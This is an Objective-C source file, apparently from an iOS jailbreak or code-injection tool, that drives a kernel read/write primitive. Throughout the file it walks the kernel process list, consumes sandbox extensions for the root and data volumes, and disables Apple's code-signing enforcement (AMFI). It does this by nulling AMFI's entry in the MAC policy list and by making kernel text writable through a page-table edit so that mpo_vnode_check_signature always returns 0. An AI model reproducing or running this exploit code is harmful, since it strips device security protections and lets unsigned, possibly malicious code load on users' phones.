// Kernel.m - see Kernel.h.
#import "Kernel.h"
#import "krw_ext.h"
#import "sandbox_token.h"
#import <UIKit/UIKit.h>
#include <unistd.h>

extern void app_log(const char *line);
extern int64_t sandbox_extension_consume(const char *token);
static void L(NSString *f, ...) { va_list ap; va_start(ap, f); NSString *s = [[NSString alloc] initWithFormat:f arguments:ap]; va_end(ap); app_log(s.UTF8String); }

static KRWProcessLayout gLayout; static KRWInfo gInfo; static uint64_t gProc, gTask; static int gBulk, gSocket; static double gT0;

uint64_t fc_strip(uint64_t pointer) {
    register uint64_t x0 __asm__("x0") = pointer; __asm__(".long 0xdac147e0" : "+r"(x0));      // xpacd x0
    return x0;
}
// A read of an address that is not kernel memory is a panic ("kaddr not in kernel"), and an address is only as good
// as the structure offset or pointer decoding it came from. On kernels with 39-bit addresses (A13 ... A17: the image
// at 0xfffffff0..., the zone map 24 to 64 GB wide) nothing is read outside the image and 96 GB around this app's
// own proc; a wrongly decoded pointer there is 256 GB off. Kernels with 47-bit addresses spread their heap over
// hundreds of GB, so there only the address range itself is checked.
static uint64_t gHeapAnchor;
int fc_kernel_39bit(void) { return (gInfo.kernelBase >> 40) == 0xffffff; }
static int addr_ok(uint64_t a) {
    uint64_t v = a | 0xff00000000000000ull, base = gInfo.kernelBase | 0xff00000000000000ull, heap = gHeapAnchor | 0xff00000000000000ull;
    if (v >= base - 0x4000000ull && v < base + 0x10000000ull) return 1;
    if (fc_kernel_39bit() && gHeapAnchor) return (v > heap ? v - heap : heap - v) < (96ull << 30);       // (a sum would wrap: the heap is near the top)
    return v >= 0xfffffe0000000000ull && v < 0xfffffffffffff000ull;
}
int fc_kread(uint64_t address, void *out, uint32_t size) {
    if (!addr_ok(address) || !addr_ok(address + size - 1)) {
        static int said; if (said++ < 4) L(@"[K] read of 0x%llx refused: not an address of kernel memory", address);
        return -1;
    }
    return krw_kreadbuf(address, out, size) == KRWStatusOK ? 0 : -1;
}
static int kptr(uint64_t p) { uint64_t u = p | 0x0f00000000000000ull; return u >= 0xfffffe0000000000ull && u < 0xfffffffffffff000ull; }

int fc_kwrite64(const char *what, uint64_t address, uint64_t value, int live) {
    uint64_t old = 0, now = 0;
    if ((address & 7) || fc_kread(address, &old, 8)) { L(@"[K] %s: cannot read 0x%llx", what, address); return -1; }
    if (old == value) return 0;
    for (int attempt = 0; attempt < 3; attempt++) {
        // socket carrier: one direct eight-byte copy
        int s = gSocket ? krw_kwritebuf(address, &value, 8) : !value ? krw_kzero64(address) : value > old ? krw_kmax64(address, value) : krw_kwrite64_exact(address, value);
        if (s != KRWStatusOK) { L(@"[K] %s: store at 0x%llx failed: %@", what, address, krw_last_error()); return -1; }
        if (live) return 0;
        // a store can become visible a little after the call returns
        for (int i = 0; i < 40; i++) { if (fc_kread(address, &now, 8)) return -1; if (now == value) return 0; usleep(5000); }
        L(@"[K] %s: 0x%llx reads 0x%llx, wanted 0x%llx (was 0x%llx), attempt %d", what, address, now, value, old, attempt);
        old = now;
    }
    return -1;
}

// This process' proc: allproc, newest first.
static uint64_t find_proc(void) {
    uint64_t p = 0; int32_t self = getpid();
    if (fc_kread(gLayout.allproc + gInfo.kernelSlide, &p, 8)) return 0;
    if (kptr(fc_strip(p))) gHeapAnchor = fc_strip(p);
    for (int i = 0; i < 4096 && (p = fc_strip(p)) && kptr(p); i++) {
        uint64_t next = 0; int32_t pid = -1;
        if (fc_kread(p, &next, 8) || fc_kread(p + gLayout.procPidOffset, &pid, 4)) return 0;
        if (pid == self) return p;
        p = next;
    }
    return 0;
}
uint64_t fc_proc(void) { return gProc; }
uint64_t fc_task(void) { return gTask; }

// Any other process: allproc, newest first.
static uint64_t proc_by_pid(pid_t want) {
    uint64_t p = 0;
    if (fc_kread(gLayout.allproc + gInfo.kernelSlide, &p, 8)) return 0;
    for (int i = 0; i < 4096 && (p = fc_strip(p)) && kptr(p); i++) {
        uint64_t next = 0; int32_t pid = -1;
        if (fc_kread(p, &next, 8) || fc_kread(p + gLayout.procPidOffset, &pid, 4)) return 0;
        if (pid == want) return p;
        p = next;
    }
    return 0;
}

// The MAC framework walks mac_policy_list (security/mac_internal.h: numloaded, max, maxindex, staticmax,
// chunks, freehint, then entries - one { struct mac_policy_conf *mpc } each) on every check and skips a
// NULL mpc. Clearing AMFI's entry turns its hooks (mpo_vnode_check_signature, slot 304 of mpc->mpc_ops,
// see MAC_CHECK) off for the moment. The list is found by shape in the kernel's data; the AMFI entry is
// the one whose mpc_ops[304] is the hook address kpf derived.
static uint64_t gMacSlotAddr, gMacSavedMpc, gMacEntries; static int gMacChecked;

static int mac_in_kernel_image(uint64_t a) {
    uint64_t v = a | 0xff00000000000000ull, base = gInfo.kernelBase | 0xff00000000000000ull;
    return v >= base - 0x4000000ull && v < base + 0x10000000ull;
}

static int mac_conf_is_amfi(uint64_t mpc, uint64_t hook) {
    uint64_t ops = 0, fn = 0;
    if (fc_kread(mpc + 0x20, &ops, 8)) return 0;          // mac_policy_conf->mpc_ops
    ops = fc_strip(ops);
    if (!kptr(ops)) return 0;
    if (fc_kread(ops + 304 * 8, &fn, 8)) return 0;         // mpo_vnode_check_signature
    return fc_strip(fn) == hook;
}

int fc_mac_disable(void) {
    if (gMacSlotAddr) return 0;
    if (gMacChecked) return -1;
    gMacChecked = 1;
    uint64_t hook = krw_amfi_vnode_check_signature();
    if (!hook) { L(@"[K] mac: no AMFI hook from kpf"); return -1; }
    hook += gInfo.kernelSlide;
    // the kernel image's own segments: the top-level fileset ranges have holes that are not mapped
    static const uint64_t segs[2][2] = { { 0xfffffff00ad70000ull, 0xd4000ull }, { 0xfffffff007bc8000ull, 0xd4000ull } };
    for (int s = 0; s < 2 && !gMacSlotAddr; s++) {
        uint64_t base = segs[s][0] + gInfo.kernelSlide, size = segs[s][1];
        uint8_t *buf = malloc((size_t)size);
        if (!buf) return -1;
        uint64_t got = 0;
        while (got < size) {
            uint32_t n = (uint32_t)(size - got > 0x10000 ? 0x10000 : size - got);
            if (fc_kread(base + got, buf + got, n)) break;
            got += n;
        }
        L(@"[K] mac: scanned 0x%llx bytes at 0x%llx", got, base);
        for (uint64_t off = 0; off + 32 <= got && !gMacSlotAddr; off += 8) {
            uint32_t *w = (uint32_t *)(buf + off);
            uint32_t num = w[0], mx = w[1], mi = w[2], sm = w[3], ch = w[4], fh = w[5];
            if (num < 1 || num > 16 || mx < num || mx > 1024 || mi > mx || sm > mx || ch < 1 || ch > 8 || fh > mx) continue;
            uint64_t entries = *(uint64_t *)(buf + off + 24);
            if (!kptr(entries) || (entries & 7)) continue;
            L(@"[K] mac cand at 0x%llx: n=%u max=%u maxindex=%u staticmax=%u chunks=%u freehint=%u entries=0x%llx", base + off, num, mx, mi, sm, ch, fh, entries);
            for (uint32_t i = 0; i < mx && i < 64; i++) {
                uint64_t mpc = 0;
                if (fc_kread(entries + 8 * i, &mpc, 8)) break;
                if (!kptr(mpc)) continue;
                if (!mac_conf_is_amfi(fc_strip(mpc), hook)) continue;
                gMacSlotAddr = entries + 8 * i; gMacSavedMpc = mpc; gMacEntries = entries;
                L(@"[K] mac: mac_policy_list at 0x%llx: AMFI is entry %u (mpc 0x%llx)", base + off, i, mpc);
                break;
            }
        }
        free(buf);
    }
    if (!gMacSlotAddr) { L(@"[K] mac: AMFI entry not found"); return -1; }
    if (mac_in_kernel_image(gMacEntries)) {
        L(@"[K] mac: entries 0x%llx are the static array (SECURITY_READ_ONLY_LATE): not writing, this route is blocked", gMacEntries);
        gMacSlotAddr = 0; return -2;
    }
    if (fc_kwrite64("mac entry", gMacSlotAddr, 0, 0)) return -1;
    L(@"[K] mac: entry at 0x%llx cleared to NULL", gMacSlotAddr);
    return 0;
}
int fc_mac_restore(void) {
    if (!gMacSlotAddr) return -1;
    int r = fc_kwrite64("mac entry", gMacSlotAddr, gMacSavedMpc, 0);
    L(@"[K] mac: AMFI entry restored to 0x%llx (%d)", gMacSavedMpc, r);
    gMacSlotAddr = 0;
    return r;
}

// The models of the session leave copies in the ANE service's own storage: they are removed when the session is over (#68).
extern NSUInteger KRWExtPurgeLoadedModels(void);
static void purge_models(void) {
    static dispatch_queue_t q; static dispatch_once_t once; dispatch_once(&once, ^{ q = dispatch_queue_create("inject.purge", dispatch_queue_attr_make_with_qos_class(NULL, QOS_CLASS_UTILITY, 0)); });
    dispatch_async(q, ^{ double t0 = CFAbsoluteTimeGetCurrent(); NSUInteger n = KRWExtPurgeLoadedModels();
        L(@"[K] %lu models of the session removed in %.1f s", (unsigned long)n, CFAbsoluteTimeGetCurrent() - t0); });
}

// The kernel's page table (16K granule, xnu osfmk/arm64/proc_reg.h): L1 shift 36, L2 shift 25, L3 shift 14.
// xnu's phystokv(pa) (osfmk/arm64/arm_vm_init.c): walk ptov_table (at most 8 {pa, va, len} entries, longest
// segment first) for a hit, else fall back to pa - gPhysBase + gVirtBase. The kernelcache has no symbol for
// it and not even its panic text, so the table is found by its shape in the kernel's data segments
// (__DATA_CONST and __DATA, unslid): an entry whose range holds ttep and maps it to tte (the root table pair
// read from kernel_pmap_store) is the right one.
static struct { uint64_t pa, va, len; } gPtov[8];
static int gPtovN;

static int ptov_shape(uint64_t pa, uint64_t va, uint64_t len) {
    return pa && pa < 0x100000000000ull && (va >> 40) == 0xffffff && len >= 0x400000ull && len < 0x100000000000ull;
}

static void ptov_scan(uint64_t tte, uint64_t ttep) {
    // SECURITY_READ_ONLY_LATE sits in __DATA,__const (libkern/section_keywords.h), so scan __DATA first and
    // __DATA_CONST second; the scan stops after the first entry that maps the root table pair.
    static const uint64_t seg[4][2] = {
        { 0xfffffff00ad70000ull, 0xd4000ull },   // __DATA (vmsize; most of it zero in the file, filled at boot)
        { 0xfffffff00ad1c000ull, 0x4c000ull },   // __DATA_SPTM
        { 0xfffffff007bc8000ull, 0xd4000ull },   // __DATA_CONST
        { 0xfffffff00ae44000ull, 0x48000ull },   // __BOOTDATA
    };
    if (gPtovN) return;
    for (int s = 0; s < 4 && !gPtovN; s++) {
        uint64_t base = seg[s][0] + gInfo.kernelSlide, size = seg[s][1];
        uint8_t *buf = malloc((size_t)size);
        if (!buf) return;
        uint64_t got = 0;
        while (got < size) {
            uint32_t n = (uint32_t)(size - got > 0x10000 ? 0x10000 : size - got);
            if (fc_kread(base + got, buf + got, n)) break;
            got += n;
        }
        for (uint64_t off = 0; off + 24 <= got && !gPtovN; off += 8) {
            uint64_t pa = *(uint64_t *)(buf + off), va = *(uint64_t *)(buf + off + 8), len = *(uint64_t *)(buf + off + 16);
            if (!ptov_shape(pa, va, len)) continue;
            if (ttep < pa || ttep >= pa + len || ttep - pa + va != tte) continue;
            // an entry that maps the root table pair: walk back to the start of the array (stride 24), then take
            // the entries that follow it (the table is sorted longest first, at most 8 entries)
            uint64_t first = off;
            for (int back = 0; back < 8 && first >= 24; back++) {
                uint64_t p = *(uint64_t *)(buf + first - 24), v = *(uint64_t *)(buf + first - 16), l = *(uint64_t *)(buf + first - 8);
                if (!ptov_shape(p, v, l)) break;
                first -= 24;
            }
            for (int i = 0; i < 8 && first + 24 * (i + 1) <= got; i++) {
                uint64_t p = *(uint64_t *)(buf + first + 24 * i), v = *(uint64_t *)(buf + first + 24 * i + 8), l = *(uint64_t *)(buf + first + 24 * i + 16);
                if (!l) break;
                if (!ptov_shape(p, v, l)) break;
                gPtov[gPtovN].pa = p; gPtov[gPtovN].va = v; gPtov[gPtovN].len = l; gPtovN++;
            }
            L(@"[K] amfi ptov: table at 0x%llx (segment %d), %d entries", base + first, s, gPtovN);
            for (int i = 0; i < 24 && off + (uint64_t)i * 8 + 8 <= got; i++)
                L(@"[K] amfi ptov word %+d: 0x%llx", i, *(uint64_t *)(buf + off + (uint64_t)i * 8));
        }
        free(buf);
    }
    if (!gPtovN) { L(@"[K] amfi ptov: no ptov_table entry maps ttep 0x%llx to tte 0x%llx", ttep, tte); return; }
    for (int i = 0; i < gPtovN; i++)
        L(@"[K] amfi ptov[%d]: pa 0x%llx va 0x%llx len 0x%llx", i, gPtov[i].pa, gPtov[i].va, gPtov[i].len);
}

// the PA to VA mapping for a translation table page: ptov_table only (the gVirtBase/gPhysBase fallback has no
// symbol either; a miss is reported rather than guessed)
static uint64_t phystokv_pa(uint64_t pa) {
    for (int i = 0; i < gPtovN; i++)
        if (pa >= gPtov[i].pa && pa < gPtov[i].pa + gPtov[i].len) return pa - gPtov[i].pa + gPtov[i].va;
    return 0;
}

// kernel_pmap_store (found by kpf) starts with tte (root table VA) and ttep (the same table's physical
// address); delta = tte - ttep turns the physical address of a next-level table into a VA.
static int pt_walk(uint64_t va, uint64_t *slot, uint64_t *entry) {
    uint64_t kpm = krw_kernel_pmap_store();
    if (!kpm) return -1;
    uint64_t live = kpm + gInfo.kernelSlide, tte = 0, ttep = 0;
    if (fc_kread(live, &tte, 8) || fc_kread(live + 8, &ttep, 8)) return -2;
    if (!kptr(tte) || !ttep) return -3;
    uint64_t delta = tte - ttep, table = tte;
    uint64_t van = va & 0x7fffffffffull;      // 39-bit VA space: T1SZ_BOOT = 25 (16K, sub-page L1)
    L(@"[K] amfi pt: kpm 0x%llx tte 0x%llx ttep 0x%llx delta 0x%llx", live, tte, ttep, delta);
    ptov_scan(tte, ttep);
    for (int level = 1; level <= 3; level++) {
        unsigned shift = level == 1 ? 36 : level == 2 ? 25 : 14;
        uint64_t at = table + ((van >> shift) & 0x7ff) * 8, e = 0;
        if (fc_kread(at, &e, 8)) return -4;
        L(@"[K] amfi pt L%d idx 0x%x at 0x%llx -> %016llx", level, (unsigned)((van >> shift) & 0x7ff), at, e);
        if (!(e & 1)) return -5;
        if (level == 3) { *slot = at; *entry = e; return 0; }
        if ((e & 3) == 1) return -6;                    // block mapping: no L3 entry
        uint64_t tpa = e & 0x0000fffffffff000ull;
        table = phystokv_pa(tpa);
        if (!table) { L(@"[K] amfi pt L%d: no mapping for table PA 0x%llx", level, tpa); return -8; }
        L(@"[K] amfi pt L%d table PA 0x%llx -> VA 0x%llx", level, tpa, table);
    }
    return -7;
}

// AMFI: make mpo_vnode_check_signature (found in the kernelcache by kpf) return 0 at once, so that
// dyld's fcntl(F_ADDFILESIGS_RETURN) accepts a dylib whose signature does not match the host app.
// The hook is in read-only kernel text: a store there faults. Flip its page table entry to writable from
// krw (page table memory itself is writable), write, put the entry back.
// The hook is entered with a signed LR (it opens with BTI c ; PACIBSP and ends with RETAB): keep the
// landing pad and the signing instruction, then return: mov w0, #0 ; retab.
static void amfi_apply(void) {
    uint64_t v = krw_amfi_vnode_check_signature();
    if (!v) { L(@"[K] amfi mpo_vnode_check_signature: not found in the kernelcache"); return; }
    uint64_t live = v + gInfo.kernelSlide, hdr = 0;
    if (fc_kread(live, &hdr, 8)) { L(@"[K] amfi mpo_vnode_check_signature: cannot read 0x%llx", live); return; }
    uint32_t w0 = (uint32_t)hdr, w1 = (uint32_t)(hdr >> 32);
    if (w0 != 0xd503245fu || (w1 != 0xd503237fu && w1 != 0xdac1a7feu)) {
        L(@"[K] amfi mpo_vnode_check_signature at 0x%llx: unexpected prologue %08x %08x, not patched", live, w0, w1); return;
    }
    uint64_t at = live + 8, val = 0xd65f0fff52800000ull, slot = 0, pte = 0;
    int pr = pt_walk(at, &slot, &pte);
    if (pr) { L(@"[K] amfi: page table walk failed (%d) for 0x%llx", pr, at); return; }
    L(@"[K] amfi: PTE at 0x%llx = %016llx (AP=%u, type=%llu)", slot, pte,
      (unsigned)((pte >> 6) & 3), (unsigned long long)(pte & 3));
    if ((pte & 3) != 3) { L(@"[K] amfi: the entry is not a page entry"); return; }
    uint64_t wpte = pte & ~(3ull << 6);        // AP=00: EL1 read/write, EL0 no access
    if (fc_kwrite64("amfi pte", slot, wpte, 0)) return;
    int e = fc_kwrite64("amfi vnode_check_signature", at, val, 0);
    int rr = fc_kwrite64("amfi pte restore", slot, pte, 0);
    uint64_t chk = 0; fc_kread(at, &chk, 8);
    L(@"[K] amfi mpo_vnode_check_signature at 0x%llx: %s (now %016llx; pte back %d)", live,
      e ? "write failed" : "returning 0 from now on", chk, rr);
}

int kernel_run(void (*hook)(void)) {
    // The engine's own log: shown as it comes with the launch argument "klog"; else its last lines are kept and
    // shown when the session fails, so that a report of a failure carries them.
    static NSMutableArray<NSString *> *tail; static dispatch_once_t once; dispatch_once(&once, ^{ tail = [NSMutableArray array]; });
    @synchronized (tail) { [tail removeAllObjects]; }
    BOOL live = [NSProcessInfo.processInfo.arguments containsObject:@"klog"];
    krw_log_block_t logger = ^(NSString *line) {
        if ([line hasPrefix:@"KASLR DISCLOSURE"]) return;
        if ([line hasPrefix:@"KASLR downloading"]) L(@"[K] downloading the kernelcache of this iOS version (about 25 MB, only the first time), please wait");
        NSString *text = [NSString stringWithFormat:@"[K] %6.2f %@", CFAbsoluteTimeGetCurrent() - gT0, line];
        if (live) app_log(text.UTF8String); else @synchronized (tail) { [tail addObject:text]; if (tail.count > 30) [tail removeObjectAtIndex:0]; }
    };
    double t0 = CFAbsoluteTimeGetCurrent(); int rc = -1; gT0 = t0;
    // A session must be closed by the process that opened it: the fast read path stays redirected otherwise, and the
    // next session hangs until a reboot. Ask for background time so that leaving the app does not suspend it half-way.
    UIApplication *app = UIApplication.sharedApplication; __block UIBackgroundTaskIdentifier task = UIBackgroundTaskInvalid;
    task = [app beginBackgroundTaskWithName:@"kernel session" expirationHandler:^{ app_log("[K] background time is over while the kernel session is open"); [app endBackgroundTask:task]; task = UIBackgroundTaskInvalid; }];
    // The plan that worked on this device before is kept (see gKRWExtGenericS9).
    NSUserDefaults *ud = NSUserDefaults.standardUserDefaults; gKRWExtGenericS9 = [ud boolForKey:@"krw.genericS9"];
    int s = krw_init(logger);
    if (s != KRWStatusOK && !gKRWExtGenericS9 && [krw_last_error() containsString:@"did not reach the pinned post-store failure: loaded=1"]) {
        L(@"[K] the native zero model loaded completely on this device (%@): trying the generic models", krw_last_error());
        gKRWExtGenericS9 = 1; s = krw_init(logger);
        if (s == KRWStatusOK) [ud setBool:YES forKey:@"krw.genericS9"]; else gKRWExtGenericS9 = 0;
    }
    if (s != KRWStatusOK) {
        NSArray *lines; @synchronized (tail) { lines = [tail copy]; } for (NSString *line in lines) app_log(line.UTF8String);
        L(@"[K] RESULT: kernel read/write not available (%d): %@", s, krw_last_error()); purge_models();
        if (task != UIBackgroundTaskInvalid) [app endBackgroundTask:task];
        return -1; }
    gInfo = krw_info(); gSocket = krw_ext_socket_carrier();
    L(@"[K] %.1f s: kernel read/write ready (slide 0x%llx, %s carrier)", CFAbsoluteTimeGetCurrent() - t0, gInfo.kernelSlide, gSocket ? "socket" : "ANE");
    do {
        if (!krw_process_layout(&gLayout)) { L(@"[K] RESULT: no process layout for this kernel (%@)", krw_ext_last_error()); break; }
        NSString *why = nil; NSDictionary<NSString *, NSString *> *tokens = krw_sandbox_issue_tokens(@[@"/private/var", @"/"], logger, &why);
        int used = 0; for (NSString *path in tokens) if (sandbox_extension_consume(tokens[path].UTF8String) >= 0) used++;
        if (!used) { L(@"[K] RESULT: no sandbox extension for the data volume (%@)", why); break; }
        L(@"[K] %.1f s: read-write sandbox extensions: %d", CFAbsoluteTimeGetCurrent() - t0, used);
        // ANE carrier: a bulk session makes reads 16-byte copies. The socket carrier reads directly.
        if (!gSocket) { if (krw_kread_bulk_session_begin() != KRWStatusOK) { L(@"[K] RESULT: fast kernel reads are not available on this device (%@)", krw_last_error()); break; } gBulk = 1; }
        uint64_t ro = 0, back = 0, task = 0;
        // The list changes while it is walked (a process that starts or ends): a walk that did not get here is repeated.
        gProc = find_proc(); for (int i = 0; i < 4 && !gProc; i++) { usleep(300000); gProc = find_proc(); }
        if (!gProc || fc_kread(gProc + gLayout.procROOffset, &ro, 8) || fc_kread(fc_strip(ro), &back, 8) || fc_kread(fc_strip(ro) + 8, &task, 8) ||
            ((fc_strip(back) ^ gProc) & 0x00ffffffffffffffull) || !kptr(fc_strip(task))) { L(@"[K] RESULT: own proc / task not found (proc 0x%llx ro 0x%llx task 0x%llx)", gProc, ro, task); }
        else { gTask = fc_strip(task); L(@"[K] %.1f s: proc 0x%llx task 0x%llx", CFAbsoluteTimeGetCurrent() - t0, gProc, gTask); amfi_apply(); fc_mac_disable(); hook(); rc = 0; }
    } while (0);
    if (gBulk) { krw_kread_bulk_session_end(); gBulk = 0; }
    int closed = krw_deinit();
    L(@"[K] %.1f s: kernel session closed (%d)", CFAbsoluteTimeGetCurrent() - t0, closed); purge_models();
    if (task != UIBackgroundTaskInvalid) [app endBackgroundTask:task];
    return rc;
}

static void selftest_hook(void) {
    static uint8_t a[0x400], b[0x400]; double t0 = CFAbsoluteTimeGetCurrent();
    int bad = fc_kread(gTask & ~0xfull, a, sizeof a) || fc_kread(gTask & ~0xfull, b, sizeof b);
    uint64_t back = 0; if (!bad) memcpy(&back, a + 0, 8);
    L(@"[K] self test: 2 x 0x400 bytes of the own task in %.0f ms (%d qwords differ between the two reads)", (CFAbsoluteTimeGetCurrent() - t0) * 1e3, ({ int d = 0; for (int i = 0; i < 0x400; i += 8) d += memcmp(a + i, b + i, 8) != 0; d; }));
    L(@"[K] RESULT: kernel self test %s (task - proc = 0x%llx)", bad ? "FAILED" : "passed", gTask - gProc);
}
int kernel_selftest(void) { return kernel_run(selftest_hook); }
